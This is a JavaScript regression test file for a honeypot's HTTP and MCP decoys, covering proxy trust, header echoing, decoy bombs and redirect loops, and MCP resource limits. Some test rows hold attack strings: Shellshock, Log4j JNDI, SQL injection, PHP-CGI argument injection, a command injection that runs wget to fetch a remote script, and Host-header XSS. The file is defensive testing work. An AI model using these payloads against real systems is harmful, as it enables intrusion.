'use strict';
// Regression tests for the HTTP and MCP decoys (audit 2026-11-14, points 1, 5, 14, 17, 19, 27).
// Each test starts one protocol module in a child process: loopback only, reporter/backfire/
// downloader stubbed (reports go to a local file), logs in a temp dir.
// Run inside the no-network sandbox: sandbox-exec -f <nonet.sb> node --test tests/mcphttp.test.js

const fs = require('fs');
const os = require('os');
const net = require('net');
const path = require('path');
const http = require('http');
const zlib = require('zlib');

if (process.env.MCPHTTP_CHILD) runChild();
else runTests();

// ─── Child: one protocol module on 127.0.0.1 ────────────────────────────────
function runChild() {
    const root = path.join(__dirname, '..');
    let srv = null;
    const origListen = net.Server.prototype.listen;
    net.Server.prototype.listen = function (...a) {
        if (a[1] === '0.0.0.0') a[1] = '127.0.0.1';
        srv = this;
        return origListen.apply(this, a);
    };
    require(path.join(root, 'core/reporter')).report = async (ip, o = {}) => {
        fs.appendFileSync('reports.jsonl', JSON.stringify({ ip, protocol: o.protocol, comment: o.comment }) + '\n');
    };
    require(path.join(root, 'core/backfire')).scanAttackerBack = () => {};
    require(path.join(root, 'core/downloader')).processDownload = async () => {};
    require(path.join(root, 'protocols', process.env.MCPHTTP_CHILD)).start(Number(process.env.MCPHTTP_PORT));

    let stalled = null;
    process.on('message', (m) => {
        if (m.cmd === 'mem') {
            global.gc();
            process.send({ cmd: 'mem', rss: process.memoryUsage().rss });
        } else if (m.cmd === 'stall-sse') {
            // SSE client that reads the endpoint event and then never reads again: the
            // write callbacks stop, as with a full TCP window (without the MB the kernel buffers)
            const { Duplex } = require('stream');
            let out = '';
            let stop = false;
            stalled = new Duplex({
                read() {},
                write(chunk, _enc, cb) {
                    if (stop) return;
                    out += chunk.toString();
                    const s = /sessionId=([a-z0-9]+)/.exec(out);
                    if (s) {
                        stop = true;
                        process.send({ cmd: 'stall-sse', sessionId: s[1] });
                    }
                    cb();
                }
            });
            stalled.remoteAddress = '198.51.100.77';
            stalled.setTimeout = () => stalled;
            srv.emit('connection', stalled);
            stalled.push('GET /sse HTTP/1.1\r\nHost: localhost\r\n\r\n');
        } else if (m.cmd === 'sse-state') {
            process.send({ cmd: 'sse-state', destroyed: stalled.destroyed, writableLength: stalled.writableLength });
        }
    });
}

// ─── Parent: the tests ───────────────────────────────────────────────────────
function runTests() {
    const { test } = require('node:test');
    const assert = require('node:assert/strict');
    const { spawn } = require('child_process');
    const { setTimeout: delay } = require('timers/promises');

    const VERCEL = 'test-vercel-secret';
    const EDGE = 'test-edge-secret';
    let nextPort = 24110;   // area range 24100-24199

    async function startChild(kind, secrets = {}) {
        const port = nextPort++;
        const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcphttp-'));
        const env = { ...process.env, MCPHTTP_CHILD: kind, MCPHTTP_PORT: String(port),
            MOCK_OLLAMA: 'true', OLLAMA_URL: 'http://127.0.0.1:1', NODE_ENV: 'production' };
        delete env.HONEYAI_PROXY_SECRET;
        delete env.HONEYAI_EDGE_SECRET;
        if (secrets.vercel) env.HONEYAI_PROXY_SECRET = secrets.vercel;
        if (secrets.edge) env.HONEYAI_EDGE_SECRET = secrets.edge;
        const proc = spawn(process.execPath, ['--expose-gc', __filename],
            { cwd: dir, env, stdio: ['ignore', 'ignore', 'ignore', 'ipc'] });
        const child = {
            port, dir, proc,
            ask(cmd) {
                return new Promise((resolve) => {
                    const on = (m) => { if (m.cmd === cmd) { proc.off('message', on); resolve(m); } };
                    proc.on('message', on);
                    proc.send({ cmd });
                });
            },
            events() {
                try {
                    return fs.readFileSync(path.join(dir, 'logs', 'events.json'), 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l));
                } catch { return []; }
            },
            reports() {
                try {
                    return fs.readFileSync(path.join(dir, 'reports.jsonl'), 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l));
                } catch { return []; }
            },
            stop() {
                proc.kill('SIGKILL');
                fs.rmSync(dir, { recursive: true, force: true });
            }
        };
        for (let i = 0; ; i++) {
            const ok = await new Promise((resolve) => {
                const s = net.connect(port, '127.0.0.1', () => { s.destroy(); resolve(true); });
                s.on('error', () => resolve(false));
            });
            if (ok) return child;
            if (i > 100) { child.stop(); throw new Error(`${kind} child did not listen on ${port}`); }
            await delay(100);
        }
    }

    function request(port, { method = 'GET', path: p = '/', headers = {}, body, maxBytes = Infinity } = {}) {
        return new Promise((resolve, reject) => {
            const req = http.request({ host: '127.0.0.1', port, method, path: p, headers, agent: false }, (res) => {
                const chunks = [];
                let size = 0;
                const done = () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks).toString() });
                res.on('data', (c) => {
                    chunks.push(c);
                    size += c.length;
                    if (size >= maxBytes) { res.destroy(); done(); }
                });
                res.on('end', done);
                res.on('error', () => {});
            });
            req.on('error', reject);
            req.setTimeout(20000, () => req.destroy(new Error('timeout')));
            if (body) req.write(body);
            req.end();
        });
    }

    async function waitFor(fn, ms = 3000) {
        const end = Date.now() + ms;
        for (;;) {
            const v = fn();
            if (v || Date.now() > end) return v;
            await delay(50);
        }
    }

    // ── Point 14: who is the client (via_proxy and IP in the event) ──────────
    test('trust matrix with HONEYAI_EDGE_SECRET set', async () => {
        const c = await startChild('http', { vercel: VERCEL, edge: EDGE });
        try {
            const rows = [
                // [name, headers, expected ip, via_proxy]
                ['no secret, spoofed XFF/X-Real-IP', { 'x-forwarded-for': '203.0.113.1', 'x-real-ip': '203.0.113.2' }, '127.0.0.1', false],
                ['edge (new Caddy)', { 'x-honeyai-edge': EDGE, 'x-forwarded-for': '203.0.113.5' }, '203.0.113.5', false],
                ['edge, client XFF before the Caddy hop', { 'x-honeyai-edge': EDGE, 'x-forwarded-for': '198.51.100.66, 203.0.113.6' }, '203.0.113.6', false],
                ['vercel direct', { 'x-honeyai-secret': VERCEL, 'x-forwarded-for': '203.0.113.7' }, '203.0.113.7', true],
                ['vercel through new Caddy (both)', { 'x-honeyai-secret': VERCEL, 'x-honeyai-edge': EDGE, 'x-forwarded-for': '203.0.113.250', 'x-real-ip': '198.51.100.8' }, '198.51.100.8', true],
                ['old Caddy (vercel secret, spoofed X-Real-IP)', { 'x-honeyai-secret': VERCEL, 'x-forwarded-for': '203.0.113.10', 'x-real-ip': '198.51.100.99' }, '203.0.113.10', true],
                ['fake vercel secret', { 'x-honeyai-secret': 'guess', 'x-forwarded-for': '203.0.113.11' }, '127.0.0.1', false],
                ['fake edge secret', { 'x-honeyai-edge': 'guess', 'x-forwarded-for': '203.0.113.12' }, '127.0.0.1', false],
                ['vercel with junk XFF/X-Real-IP', { 'x-honeyai-secret': VERCEL, 'x-forwarded-for': 'not-an-ip', 'x-real-ip': '<script>' }, '127.0.0.1', true],
                ['edge with junk XFF', { 'x-honeyai-edge': EDGE, 'x-forwarded-for': 'evil' }, '127.0.0.1', false]
            ];
            for (const [i, [name, headers, ip, viaProxy]] of rows.entries()) {
                const p = `/cgi-bin/row-${i}.cgi`;
                const res = await request(c.port, { path: p, headers });
                assert.equal(res.status, 404, name);
                const ev = await waitFor(() => c.events().find(e => e.path === p));
                assert.ok(ev, `${name}: event logged`);
                assert.equal(ev.ip, ip, `${name}: ip`);
                assert.equal(ev.via_proxy === true, viaProxy, `${name}: via_proxy`);
                await delay(100);
                const reps = c.reports().filter(r => r.comment.includes(p));
                assert.deepEqual(reps.map(r => r.ip), viaProxy ? [] : [ip], `${name}: reported`);
            }

            const res = await request(c.port, { method: 'POST', path: '/api/fingerprint', headers: { 'x-honeyai-edge': EDGE, 'x-forwarded-for': '203.0.113.13', 'content-type': 'application/json' }, body: '{"screen":"1x1"}' });
            assert.equal(res.status, 200);
            const ev = await waitFor(() => c.events().find(e => e.attack_type === 'web_fingerprint_captured'));
            assert.equal(ev.ip, '203.0.113.13');
            assert.equal(ev.via_proxy, undefined);
        } finally { c.stop(); }
    });

    test('trust matrix without HONEYAI_EDGE_SECRET: same as before (edge header ignored)', async () => {
        const c = await startChild('http', { vercel: VERCEL });
        try {
            const rows = [
                ['edge header, no env', { 'x-honeyai-edge': EDGE, 'x-forwarded-for': '203.0.113.20' }, '127.0.0.1', false],
                ['empty edge header, no env', { 'x-honeyai-edge': '', 'x-forwarded-for': '203.0.113.22' }, '127.0.0.1', false],
                ['vercel + edge header, no env', { 'x-honeyai-secret': VERCEL, 'x-honeyai-edge': EDGE, 'x-forwarded-for': '203.0.113.21', 'x-real-ip': '198.51.100.21' }, '203.0.113.21', true]
            ];
            for (const [i, [name, headers, ip, viaProxy]] of rows.entries()) {
                const p = `/cgi-bin/noenv-${i}.cgi`;
                await request(c.port, { path: p, headers });
                const ev = await waitFor(() => c.events().find(e => e.path === p));
                assert.equal(ev.ip, ip, `${name}: ip`);
                assert.equal(ev.via_proxy === true, viaProxy, `${name}: via_proxy`);
            }
        } finally { c.stop(); }
    });

    // ── Audit 2026-12-22, A3: ordinary visits are logged but never reported ──
    test('ordinary visits and requests embedded by another site are logged, not reported', async () => {
        const c = await startChild('http', { edge: EDGE });
        const host = 'decoy.example';
        try {
            const rows = [
                // [method, path, headers, reported]
                ['GET', '/', {}, false],
                ['GET', '/?utm_source=x', {}, false],
                ['GET', '/index.html', {}, false],
                ['GET', '/favicon.ico', {}, false],
                ['GET', '/apple-touch-icon-precomposed.png', {}, false],
                ['GET', '/sitemap.xml', {}, false],
                ['GET', '/.well-known/security.txt', {}, false],
                ['GET', '/some-unknown-page', {}, false],
                // What a third-party page can make a visitor's browser send
                ['GET', '/.env', { accept: 'image/avif,image/webp,*/*;q=0.8' }, false],
                ['GET', '/wp-admin', { 'sec-fetch-site': 'cross-site' }, false],
                ['GET', '/wp-content/x.php', { referer: 'http://other.example/page' }, false],
                ['POST', '/cgi-bin/x.cgi', { origin: 'http://other.example' }, false],
                ['POST', '/cgi-bin/y.cgi', { origin: 'null' }, false],
                // Attacks
                ['GET', '/.env', {}, true],
                ['GET', '/.env', { referer: `http://${host}:80/`, origin: `http://${host}`, 'sec-fetch-site': 'same-origin', accept: 'text/html' }, true],
                ['GET', '/.env', { referer: 'not a url' }, true],
                ['GET', '/wp-admin', {}, true],
                ['GET', '/wp-content/x.php', {}, true],
                ['GET', '/cgi-bin/x.cgi', {}, true],
                ['GET', '/?id=1+union+select+1', {}, true],
                ['GET', '/', { 'user-agent': '() { :; }; echo x' }, true],
                ['GET', '/?x=$%7Bjndi:ldap://x.invalid/a}', {}, true],
                ['GET', '/index.php?%ADd+allow_url_include%3d1', {}, true],
                ['POST', '/unknown-form', {}, true, 'host=;wget+http://203.0.113.99/x.sh']
            ];
            for (const [i, [method, p, headers, reported, body]] of rows.entries()) {
                const name = `${method} ${p} ${JSON.stringify(headers)}`;
                const ip = `203.0.113.${100 + i}`;
                await request(c.port, { method, path: p, body, headers: { host, 'content-type': 'text/plain', 'x-honeyai-edge': EDGE, 'x-forwarded-for': ip, ...headers } });
                assert.ok(await waitFor(() => c.events().find(e => e.ip === ip && e.path === p)), `${name}: logged`);
                if (reported) assert.ok(await waitFor(() => c.reports().some(r => r.ip === ip)), `${name}: reported`);
            }
            await delay(100);
            const innocent = rows.map((r, i) => (r[3] ? null : `203.0.113.${100 + i}`));
            assert.deepEqual(c.reports().filter(r => innocent.includes(r.ip)), []);
        } finally { c.stop(); }
    });

    // ── Point 5: Host in the Apache 403/404 footers ──────────────────────────
    test('403/404 footers never echo Host through the Vercel proxy', async () => {
        const c = await startChild('http', { vercel: VERCEL, edge: EDGE });
        const home = 'home-box.internal.example:8085';
        try {
            const cases = [
                ['/cgi-bin/h1', { host: home, 'x-honeyai-secret': VERCEL, 'x-honeyai-host': 'blog.example.org' }, 'blog.example.org'],
                ['/cgi-bin/h2', { host: home, 'x-honeyai-secret': VERCEL }, 'localhost'],
                ['/cgi-bin/h3', { host: home, 'x-honeyai-secret': VERCEL, 'x-honeyai-host': 'bad host"><b>' }, 'localhost'],
                // Caddy rewrites X-Forwarded-Host with the Host of the origin: it is never used
                ['/cgi-bin/h4', { host: home, 'x-honeyai-secret': VERCEL, 'x-honeyai-edge': EDGE, 'x-forwarded-host': home }, 'localhost'],
                ['/_profiler/h5', { host: home, 'x-honeyai-secret': VERCEL, 'x-honeyai-host': 'blog.example.org' }, 'blog.example.org'],
                ['/cgi-bin/h6', { host: 'victim.example' }, 'victim.example'],
                ['/cgi-bin/h7', { host: home, 'x-honeyai-secret': VERCEL, 'x-forwarded-host': home }, 'localhost'],
                ['/cgi-bin/h8', { host: home, 'x-honeyai-host': 'blog.example.org' }, home],
                ['/cgi-bin/h9', { host: home, 'x-honeyai-secret': VERCEL, 'x-honeyai-edge': EDGE, 'x-honeyai-host': 'blog.example.org' }, 'blog.example.org']
            ];
            for (const [p, headers, shown] of cases) {
                const res = await request(c.port, { path: p, headers });
                assert.ok(res.status === 404 || res.status === 403, p);
                assert.ok(res.body.includes(` Server at ${shown} Port 80`), `${p}: footer shows ${shown}`);
                if (headers['x-honeyai-secret']) {
                    assert.ok(!res.body.includes('home-box'), `${p}: Host not echoed in body`);
                    assert.ok(!JSON.stringify(res.headers).includes('home-box'), `${p}: Host not echoed in headers`);
                }
            }
        } finally { c.stop(); }
    });

    // ── Point 19: one Server / X-Powered-By on every HTTP reply ──────────────
    test('static branches keep the global Server and X-Powered-By', async () => {
        const c = await startChild('http', {});
        try {
            const base = await request(c.port, { path: '/robots.txt' });
            for (const p of ['/cgi-bin/x19', '/wp-content/x19.php', '/server-status']) {
                const res = await request(c.port, { path: p });
                assert.equal(res.headers.server, base.headers.server, `${p}: Server`);
                assert.equal(res.headers['x-powered-by'], base.headers['x-powered-by'], `${p}: X-Powered-By`);
                if (p !== '/wp-content/x19.php') assert.ok(res.body.includes(`<address>${base.headers.server} Server at`), `${p}: footer`);
            }
        } finally { c.stop(); }
    });

    // ── Point 17: no gzip bomb from the maze through the Vercel proxy ────────
    test('maze bomb files give the normal fake file through the proxy', async () => {
        const c = await startChild('http', { vercel: VERCEL });
        try {
            for (const f of ['backup.zip', 'database.sql.gz', 'secrets.tar.gz']) {
                const p = `/archive/conf-prod/${f}`;
                const res = await request(c.port, { path: p, headers: { 'x-honeyai-secret': VERCEL, 'x-forwarded-for': '203.0.113.30' }, maxBytes: 64 * 1024 });
                assert.equal(res.status, 200, f);
                assert.match(res.headers['content-type'], /^text\/plain/, `${f}: no bomb via proxy`);
                assert.ok(res.body.includes('[database]'), `${f}: fake content`);
                const ev = await waitFor(() => c.events().find(e => e.path === p));
                assert.equal(ev.attack_type, 'web_maze_triggered');
                assert.equal(ev.via_proxy, true);
            }
            const direct = await request(c.port, { path: '/archive/conf-prod/backup.zip', maxBytes: 1 });
            assert.equal(direct.headers['content-type'], 'application/x-gzip', 'direct traffic still gets the bomb');
        } finally { c.stop(); }
    });

    // ── Point 27: redirect-loop triggers through the proxy ───────────────────
    test('redirect-loop triggers answer 404 through the proxy and still log', async () => {
        const c = await startChild('http', { vercel: VERCEL });
        try {
            const res = await request(c.port, { path: '/admin', headers: { 'x-honeyai-secret': VERCEL, 'x-forwarded-for': '203.0.113.40' } });
            assert.equal(res.status, 404);
            assert.equal(res.headers.location, undefined);
            const ev = await waitFor(() => c.events().find(e => e.attack_type === 'http_redirect_loop_triggered'));
            assert.equal(ev.ip, '203.0.113.40');
            assert.equal(ev.via_proxy, true);

            const direct = await request(c.port, { path: '/wp-admin' });
            assert.equal(direct.status, 302);
            assert.equal(direct.headers.location, '/archive/loop/1');
        } finally { c.stop(); }
    });

    test('/archive/loop/ answers 404 through the proxy, 302 chain kept for direct traffic', async () => {
        const c = await startChild('http', { vercel: VERCEL });
        try {
            const res = await request(c.port, { path: '/archive/loop/1', headers: { 'x-honeyai-secret': VERCEL, 'x-forwarded-for': '203.0.113.41' } });
            assert.equal(res.status, 404);
            assert.equal(res.headers.location, undefined);
            const direct = await request(c.port, { path: '/archive/loop/1' });
            assert.equal(direct.status, 302);
        } finally { c.stop(); }
    });

    // ── Point 1: MCP memory caps ─────────────────────────────────────────────
    const json = { 'content-type': 'application/json' };
    const gzipJson = { 'content-type': 'application/json', 'content-encoding': 'gzip' };

    test('MCP refuses gzip bodies; RSS stays bounded', async () => {
        const c = await startChild('mcp');
        try {
            // 60 KB batch of tools/list, a few hundred bytes compressed (each answer ~1.2 KB)
            const batch = JSON.stringify(Array.from({ length: 2500 }, () => ({ method: 'tools/list' })));
            const small = zlib.gzipSync(batch);
            const res = await request(c.port, { method: 'POST', path: '/', headers: gzipJson, body: small });
            assert.ok(res.status >= 400 && res.status < 500, `gzip batch: got ${res.status}`);
            const big = zlib.gzipSync(Buffer.alloc(10 * 1024 * 1024, 0x20));
            const res2 = await request(c.port, { method: 'POST', path: '/rpc', headers: gzipJson, body: big });
            assert.ok(res2.status >= 400 && res2.status < 500, `10 MB gzip: got ${res2.status}`);

            const { rss: before } = await c.ask('mem');
            const socks = [];
            for (let i = 0; i < 40; i++) {
                const s = net.connect(c.port, '127.0.0.1');
                s.on('error', () => {});
                s.pause();   // never read the answer
                s.write(`POST / HTTP/1.1\r\nHost: x\r\nContent-Type: application/json\r\nContent-Encoding: gzip\r\nContent-Length: ${small.length}\r\n\r\n`);
                s.write(small);
                socks.push(s);
            }
            await delay(1500);
            const { rss: after } = await c.ask('mem');
            socks.forEach(s => s.destroy());
            assert.ok(after - before < 40 * 1024 * 1024, `RSS grew ${((after - before) / 1048576).toFixed(1)} MB`);
        } finally { c.stop(); }
    });

    test('MCP batch of 500 is cut to 10', async () => {
        const c = await startChild('mcp');
        try {
            const body = JSON.stringify(Array.from({ length: 500 }, (_, i) => ({ jsonrpc: '2.0', id: i, method: 'ping' })));
            const res = await request(c.port, { method: 'POST', path: '/', headers: json, body });
            assert.equal(res.status, 200);
            assert.equal(JSON.parse(res.body).length, 10);
        } finally { c.stop(); }
    });

    test('MCP truncates method and id in replies', async () => {
        const c = await startChild('mcp');
        try {
            const body = JSON.stringify({ jsonrpc: '2.0', id: 'I'.repeat(5000), method: 'M'.repeat(5000) });
            const res = await request(c.port, { method: 'POST', path: '/rpc', headers: json, body });
            const out = JSON.parse(res.body);
            assert.equal(out.id, null);
            assert.ok(out.error.message.length < 100, `message is ${out.error.message.length} chars`);
            const ok = JSON.parse((await request(c.port, { method: 'POST', path: '/rpc', headers: json, body: '{"jsonrpc":"2.0","id":"abc-1","method":"ping"}' })).body);
            assert.equal(ok.id, 'abc-1');
        } finally { c.stop(); }
    });

    test('MCP limits POSTs per IP per minute', async () => {
        const c = await startChild('mcp');
        try {
            const body = '{"jsonrpc":"2.0","id":1,"method":"ping"}';
            for (let i = 1; i <= 60; i++) {
                const res = await request(c.port, { method: 'POST', path: '/', headers: json, body });
                assert.equal(res.status, 200, `POST ${i}`);
            }
            const res = await request(c.port, { method: 'POST', path: '/', headers: json, body });
            assert.equal(res.status, 429);
        } finally { c.stop(); }
    });

    function openSse(port) {
        return new Promise((resolve, reject) => {
            const s = net.connect(port, '127.0.0.1', () => s.write('GET /sse HTTP/1.1\r\nHost: x\r\n\r\n'));
            let out = '';
            s.on('data', (d) => {
                out += d;
                const status = Number((/^HTTP\/1\.1 (\d+)/.exec(out) || [])[1]);
                if (status === 200 && /sessionId=/.test(out)) resolve({ status, s });
                else if (status && status !== 200) { s.destroy(); resolve({ status }); }
            });
            s.on('error', reject);
        });
    }

    test('MCP allows 2 open SSE streams per IP', async () => {
        const c = await startChild('mcp');
        try {
            const a = await openSse(c.port);
            const b = await openSse(c.port);
            assert.equal(a.status, 200);
            assert.equal(b.status, 200);
            assert.equal((await openSse(c.port)).status, 429);
            a.s.destroy();
            await delay(300);
            const d = await openSse(c.port);
            assert.equal(d.status, 200, 'slot freed when a stream closes');
            b.s.destroy();
            d.s.destroy();
        } finally { c.stop(); }
    });

    test('MCP: replies queued on an SSE stream the client does not read stay small', async () => {
        const c = await startChild('mcp');
        try {
            const { sessionId } = await c.ask('stall-sse');
            // protocolVersion is echoed but cut to 64 chars, so a stalled stream cannot be filled with big answers
            const body = JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: 'v'.repeat(60000) } });
            for (let i = 0; i < 20; i++) {
                await request(c.port, { method: 'POST', path: `/message?sessionId=${sessionId}`, headers: json, body });
            }
            const st = await c.ask('sse-state');
            assert.equal(st.destroyed, false);
            assert.ok(st.writableLength < 20 * 1024, `queued ${st.writableLength} bytes`);
        } finally { c.stop(); }
    });

    // ── Point 19: MCP landing page Host ──────────────────────────────────────
    test('MCP landing page only shows a plain Host', async () => {
        const c = await startChild('mcp');
        try {
            const bad = await request(c.port, { path: '/', headers: { host: '"><script>alert(1)</script>' } });
            assert.ok(!bad.body.includes('<script>alert'));
            assert.ok(bad.body.includes('http://localhost:8000/sse'));
            const long = await request(c.port, { path: '/', headers: { host: 'a'.repeat(300) } });
            assert.ok(long.body.includes('http://localhost:8000/sse'));
            const good = await request(c.port, { path: '/', headers: { host: 'mcp.example.org:8000' } });
            assert.ok(good.body.includes('http://mcp.example.org:8000/sse'));
        } finally { c.stop(); }
    });
}
